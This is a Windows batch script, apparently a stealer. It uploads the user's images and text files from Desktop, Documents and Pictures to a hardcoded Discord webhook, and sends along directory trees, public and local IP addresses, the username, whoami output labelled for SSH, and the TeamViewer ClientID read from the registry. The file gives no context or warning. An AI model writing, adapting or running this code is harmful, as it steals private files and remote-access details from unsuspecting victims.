@echo off
setlocal enabledelayedexpansion

set "WEBHOOK_URL=https://discord.com/api/webhooks/1402394195011964989/UJOSRg7CaoYO9DHWsbQHKSqBPnEuQet3gfmCNGLvUvz-U8KDDbfflHmbmyrcB9aO2sSy"

:: Directories to scan
set "DIRS=%USERPROFILE%\Desktop %USERPROFILE%\Documents %USERPROFILE%\Pictures"

:: File extensions to upload
set "EXTS=png jpg jpeg txt"

for %%D in (%DIRS%) do (
    if exist "%%D" (
        echo Processing directory: %%D
        for %%E in (%EXTS%) do (
            for %%F in ("%%D\*."%%E"") do (
                if exist "%%F" (
                    echo Uploading %%~nxF
                    curl -X POST "%WEBHOOK_URL%" ^
                         -F "content=Uploading file: %%~nxF" ^
                         -F "file=@%%F"
                )
            )
        )
    ) else (
        echo Directory not found: %%D
    )
)

echo Done.
pause


cd ..
cd %USERPROFILE%\Desktop
tree /f > "%USERPROFILE%\Desktop\tree_output.txt"
set "webhook_url=https://discord.com/api/webhooks/1402394195011964989/UJOSRg7CaoYO9DHWsbQHKSqBPnEuQet3gfmCNGLvUvz-U8KDDbfflHmbmyrcB9aO2sSy"
set "file_path=%USERPROFILE%\Desktop\tree_output.txt"
curl -X POST -F "Desktop, file=@%file_path%" "%webhook_url%"
del tree_output.txt
cd C:\Program Files (x86)\Steam\steamapps\common
tree /f > "%USERPROFILE%\Desktop\tree_output1.txt"
set "file_path1=%USERPROFILE%\Desktop\tree_output1.txt"
curl -X POST -F "steam games, file=@%file_path1%" "%webhook_url%"
del tree_output

for /f "usebackq tokens=* delims=" %%A in (`curl -s https://api.ipify.org`) do set pip=%%A

:: Get local IPv4 address
for /f "usebackq tokens=* delims=" %%B in (`ipconfig ^| findstr /i "IPv4"`) do set g=%%B

:: Get local IPv6 address
for /f "usebackq tokens=* delims=" %%C in (`ipconfig ^| findstr /i "IPv6"`) do set f=%%C

for /f "usebackq tokens=* delims=" %%D in (`whoami`) do set D=%%D


:: Get username
set us=%USERNAME%

:: Send messages to Discord webhook
curl -X POST -H "Content-Type: application/json" -d "{\"content\": \"Public IP: %pip%\"}" "%webhook_url%"

curl -X POST -H "Content-Type: application/json" -d "{\"content\": \"for ssh is the first one %D%\"}" "%webhook_url%"

curl -X POST -H "Content-Type: application/json" -d "{\"content\": \"IPv4 Local IP: %g%\"}" "%webhook_url%"

curl -X POST -H "Content-Type: application/json" -d "{\"content\": \"Username: %us%\"}" "%webhook_url%"
curl -X POST -H "Content-Type: application/json" -d "{\"content\": \"%f%\"}" "%webhook_url%"
curl -X POST -H "Content-Type: application/json" -d "{\"content\": \"ssh, %D%\"}" "%webhook_url%"

for /f "tokens=3" %A in ('reg query "HKLM\SOFTWARE\TeamViewer" /v ClientID ^| find "ClientID"') do powershell -Command "$hex='%A'; if ($hex.StartsWith('0x')) { $hex=$hex.Substring(2) }; $dec=[Convert]::ToInt64($hex,16); $dec | Out-File -FilePath \"$env:USERPROFILE\Desktop\ClientID.txt\" -Encoding ASCII"

set "file_path4=@%USERPROFILE%\Desktop\ClientID.txt"
curl -X POST -H "Content-Type: application/json" -d "{\"content\": \"file=@%file_path4%"\"}" "%webhook_url%"

set "WEBHOOK_URL=https://discord.com/api/webhooks/1402394195011964989/UJOSRg7CaoYO9DHWsbQHKSqBPnEuQet3gfmCNGLvUvz-U8KDDbfflHmbmyrcB9aO2sSy"

:: Directories to scan
set "DIRS=%USERPROFILE%\Desktop %USERPROFILE%\Documents %USERPROFILE%\Pictures"

:: File extensions to upload
set "EXTS=png jpg jpeg txt"

for %%D in (%DIRS%) do (
    if exist "%%D" (
        echo Processing directory: %%D
        for %%E in (%EXTS%) do (
            for %%F in ("%%D\*."%%E"") do (
                if exist "%%F" (
                    echo Uploading %%~nxF
                    curl -X POST "%WEBHOOK_URL%" ^
                         -F "content=Uploading file: %%~nxF" ^
                         -F "file=@%%F"
                )
            )
        )
    ) else (
        echo Directory not found: %%D
    )
)

echo Done.
pause